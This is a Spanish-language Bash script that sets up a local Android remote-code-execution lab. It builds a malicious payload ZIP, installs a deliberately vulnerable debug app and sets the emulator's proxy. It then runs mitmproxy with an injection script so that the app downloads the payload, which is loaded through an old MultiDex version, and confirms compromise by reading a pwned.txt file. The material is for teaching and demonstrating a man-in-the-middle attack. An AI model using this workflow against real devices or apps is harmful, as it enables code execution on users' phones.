#!/bin/bash
# Script para probar el escenario completo sin Tectonic

set -e

echo "=========================================="
echo "RCE Lab - Prueba del Escenario Completo"
echo "=========================================="
echo ""

# Colores para output
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
RED='\033[0;31m'
NC='\033[0m' # No Color

# Verificar que ADB esté disponible
if ! command -v adb &> /dev/null; then
    echo -e "${RED}Error: ADB no está instalado o no está en el PATH${NC}"
    exit 1
fi

# Verificar que mitmproxy esté instalado
if ! command -v mitmdump &> /dev/null; then
    echo -e "${RED}Error: mitmproxy no está instalado. Instalar con: pip install mitmproxy${NC}"
    exit 1
fi

# Verificar que hay un dispositivo conectado
echo -e "${YELLOW}[1/7] Verificando dispositivo Android...${NC}"
if ! adb devices | grep -q "device$"; then
    echo -e "${RED}Error: No hay dispositivos Android conectados${NC}"
    echo "Conecta un emulador o dispositivo físico y ejecuta: adb devices"
    exit 1
fi
echo -e "${GREEN}✓ Dispositivo encontrado${NC}"
echo ""

# Compilar el payload
echo -e "${YELLOW}[2/7] Compilando payload malicioso...${NC}"
if [ ! -f "./build_payload.sh" ]; then
    echo -e "${RED}Error: build_payload.sh no encontrado${NC}"
    exit 1
fi
./build_payload.sh
if [ ! -f "./exploit_bundle.zip" ]; then
    echo -e "${RED}Error: No se pudo crear exploit_bundle.zip${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Payload compilado: exploit_bundle.zip${NC}"
echo ""

# Compilar e instalar la app
echo -e "${YELLOW}[3/7] Compilando e instalando la aplicación...${NC}"
./gradlew assembleDebug
if [ ! -f "./app/build/outputs/apk/debug/app-debug.apk" ]; then
    echo -e "${RED}Error: No se pudo compilar la aplicación${NC}"
    exit 1
fi

# Desinstalar versión anterior si existe
adb uninstall com.app.lab.rcelab_nowsecure 2>/dev/null || true

# Instalar la app
adb install -r ./app/build/outputs/apk/debug/app-debug.apk
echo -e "${GREEN}✓ Aplicación instalada${NC}"
echo ""

# Configurar proxy en el emulador
echo -e "${YELLOW}[4/7] Configurando proxy en el emulador...${NC}"
adb shell settings put global http_proxy 10.0.2.2:8090
echo -e "${GREEN}✓ Proxy configurado: 10.0.2.2:8090${NC}"
echo ""

# Iniciar mitmproxy
echo -e "${YELLOW}[5/7] Iniciando mitmproxy...${NC}"
echo "Ejecutando: mitmdump -s mitmproxy/inject_payload.py -p 8090"
echo -e "${GREEN}✓ Mitmproxy iniciado (ejecutar manualmente en otra terminal)${NC}"
echo ""

# Lanzar la aplicación
echo -e "${YELLOW}[6/7] Lanzando la aplicación...${NC}"
adb shell am start -n com.app.lab.rcelab_nowsecure/.MainActivity
echo -e "${GREEN}✓ Aplicación lanzada${NC}"
echo ""

echo "=========================================="
echo -e "${GREEN}Configuración completada!${NC}"
echo "=========================================="
echo ""
echo "Próximos pasos:"
echo "1. En una terminal, ejecuta: ${YELLOW}mitmdump -s mitmproxy/inject_payload.py -p 8090${NC}"
echo "2. Observa la aplicación en el emulador"
echo "3. Espera ~10 segundos para que se descargue el ZIP"
echo "4. Cierra y reabre la aplicación para activar MultiDex 1.0.1"
echo "5. Verifica que el estado cambie a COMPROMISED"
echo ""
echo "Para verificar el compromiso:"
echo "  adb shell run-as com.app.lab.rcelab_nowsecure cat files/pwned.txt"
echo ""



